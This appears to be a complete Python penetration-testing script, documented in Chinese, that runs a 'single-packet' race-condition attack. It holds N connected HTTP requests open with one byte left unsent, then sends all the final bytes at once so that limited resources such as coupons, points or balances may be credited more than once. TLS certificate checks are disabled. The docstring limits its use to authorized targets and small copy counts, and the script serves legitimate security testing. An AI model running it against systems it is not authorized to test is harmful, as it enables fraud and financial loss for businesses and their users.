#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""单包竞态执行器（last-byte sync）：把 N 个相同请求的最后一字节压到同一瞬间发出，
逼近服务端并发处理窗口（PortSwigger single-packet attack 的朴素实现）。

用法：
  python single_packet_race.py --host example.com --port 443 --tls --copies 20 \
      --req-file req.txt [--subst RAND] [--timeout 10]

req.txt 是一个完整 HTTP/1.1 请求（CRLF 行尾、以空行+可选 body 结束），
其中可含 {RAND} 占位符——每个副本会被替换成唯一随机串（防缓存/防幂等去重）。
判读：输出每个副本的状态码/长度/首行；多副本命中同一有限资源（如「仅剩 1 个」
的优惠券/积分/余额被多份入账）即竞态成立。

纪律（对齐 recon-active-probe-discipline）：
- 仅对授权目标的业务端点使用；默认 copies ≤20、间隔轮次 ≥3s；
- 资源消耗型（会真实扣减/下单的）先小样本（2-3 copies）确认可回滚再做全量；
- 不用于连接洪水；只发既定副本数。
"""
import argparse
import random
import socket
import ssl
import string
import sys


def build_request(path_req: str, subst: str) -> bytes:
    text = open(path_req, "rb").read()
    if subst:
        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
        text = text.replace(subst.encode(), token.encode())
    if not text.endswith(b"\r\n"):
        text += b"\r\n"
    return text


def main() -> int:
    ap = argparse.ArgumentParser(description="single-packet style race executor")
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--copies", type=int, default=20)
    ap.add_argument("--req-file", required=True)
    ap.add_argument("--subst", default="RAND", help="占位符，默认 RAND（请求内不替换则传空串）")
    ap.add_argument("--timeout", type=float, default=10.0)
    args = ap.parse_args()

    socks = []
    try:
        # 1) 建 N 条连接，每条发到只剩最后一字节
        partials = []
        for _ in range(args.copies):
            raw = socket.create_connection((args.host, args.port), timeout=args.timeout)
            raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            if args.tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(raw, server_hostname=args.host)
            else:
                s = raw
            req = build_request(args.req_file, args.subst)
            partials.append((s, req[:-1], req[-1:]))
            socks.append(s)
        # 2) 预发主体
        for s, body, _ in partials:
            s.sendall(body)
        # 3) 最后一字节齐发（尽量同一批系统调用）
        for s, _, last in partials:
            s.sendall(last)
        # 4) 读响应
        for i, (s, _, _) in enumerate(partials, 1):
            s.settimeout(args.timeout)
            try:
                data = s.recv(8192)
            except socket.timeout:
                data = b"<timeout>"
            head = data.split(b"\r\n", 1)[0][:120].decode("utf-8", "replace")
            print(f"copy#{i:02d} len={len(data):5d}  {head}")
        return 0
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


if __name__ == "__main__":
    sys.exit(main())
